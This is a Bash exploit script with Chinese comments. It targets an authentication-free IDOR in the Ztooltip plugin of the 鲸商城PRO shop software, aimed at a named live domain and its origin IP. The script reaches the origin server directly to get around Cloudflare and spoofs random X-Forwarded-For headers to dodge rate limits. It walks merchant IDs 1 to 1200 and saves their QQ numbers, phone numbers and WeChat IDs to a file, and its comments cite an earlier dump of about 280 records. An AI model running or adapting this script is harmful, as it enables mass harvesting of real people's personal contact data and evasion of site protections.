#!/usr/bin/env bash
# 鲸商城PRO / Ztooltip 插件 免登录商户联系方式枚举（IDOR）
# 只用 curl + jq；按需改 TARGET / ORIGIN / 区间
set -u

TARGET="f.sdyck.com"          # 站点域名
ORIGIN="16.162.16.241"        # 源站 IP（CF 后直连用；不知道就删掉 --resolve 相关参数走 DNS）
XFH="ysfaka.cc"               # 源站多域复用时指向站点主域，实测必须/建议带上
START=1
END=1200
SLEEP=0.4                     # 实测 0.35~0.5s 可跑，3.9s 最稳（防 429）
OUT="./ztooltip_dump.jsonl"
: > "$OUT"

rand_ip() { printf '%d.%d.%d.%d' $((RANDOM%223+1)) $((RANDOM%255)) $((RANDOM%255)) $((RANDOM%254+1)); }

fetch() {  # $1 = uid  $2 = method(get|post)
  local uid="$1" method="$2"
  local cf=(-s -k --noproxy '*' --resolve "${TARGET}:443:${ORIGIN}"
            -H "X-Forwarded-Host: ${XFH}"
            -H "X-Forwarded-For: $(rand_ip)"
            -H "X-Requested-With: XMLHttpRequest"
            -w '\n%{http_code}')      # 末尾追加状态码便于判活
  if [ "$method" = post ]; then
    curl "${cf[@]}" -d "uid=${uid}" "https://${TARGET}/index.php/plugin/Ztooltip/Api/fetchShopContact"
  else
    curl "${cf[@]}" "https://${TARGET}/index.php/plugin/Ztooltip/Api/fetchShopContact?uid=${uid}"
  fi
}

# ---------- 0. 阴性/阳性对照（先跑，确认判据成立再批量） ----------
echo "[*] 阳性对照 uid=2"
echo "[*] 阴性对照 bogus action（期望 404 + File Not Found，非 200 业务 JSON）"
fetch 2 get | tail -n 2
curl -s -k --noproxy '*' --resolve "${TARGET}:443:${ORIGIN}" \
     -H "X-Forwarded-Host: ${XFH}" -H "X-Forwarded-For: $(rand_ip)" \
     -w '\n%{http_code}' \
     "https://${TARGET}/index.php/plugin/Ztooltip/Api/noSuchAction?uid=2" | tail -n 2

# ---------- 1. 顺序枚举 ----------
for u in $(seq "$START" "$END"); do
  raw="$(fetch "$u" get)"
  code="$(printf '%s' "$raw" | tail -n 1)"
  body="$(printf '%s' "$raw" | sed '$d')"

  # 判据：HTTP 200 且是 code=200 的业务 JSON（404/2308B 是动作不存在）
  if [ "$code" = "200" ] && printf '%s' "$body" | grep -q '"code":200'; then
    nick="$(printf '%s' "$body" | jq -r '.data.nickname // empty' 2>/dev/null)"
    if [ -n "$nick" ]; then
      printf '%s\n' "$body" >> "$OUT"
      echo "[+] uid=$u nickname=$nick"
    fi
  else
    echo "[-] uid=$u http=$code (非业务 JSON / 已到上界或限流)"
  fi
  sleep "$SLEEP"
done

# ---------- 2. 统计与导出 ----------
# jq -s 'map(select(.data.contact_qq!="" or .data.contact_mobile!="" or .data.contact_wechat!="")) | length' "$OUT"
# jq -r '.data | [.uid,.nickname,.contact_qq,.contact_mobile,.contact_wechat] | @tsv' "$OUT"
echo "[*] 完成，非空记录数：$(wc -l < "$OUT")，落盘 $OUT"

# ---------- 复现要点备忘 ----------
# 1) 零 Cookie / 零 ticket 即可命中 —— 这就是漏洞本体（缺归属校验）。
# 2) 上界按实际站点不同：f.sdyck.com 历史 dump 最大 uid=1134（1..1134 内约 280 条非空）；
#    uid 越界不报错，返回空骨架 {"uid":N,"nickname":"","contact_qq":"",...}，据此判断区间。
# 3) 请求带 X-Forwarded-For 随机值是为绕过单 IP 限流；X-Forwarded-Host 是源站直连时的路由需要。
# 4) POST form 同样通（uid=N in body），批量脚本用 POST 可少拼 URL。
# 5) 插件名 / 控制器大小写敏感（Ztooltip、Api、fetchShopContact），路径是否带 index.php 两种都试。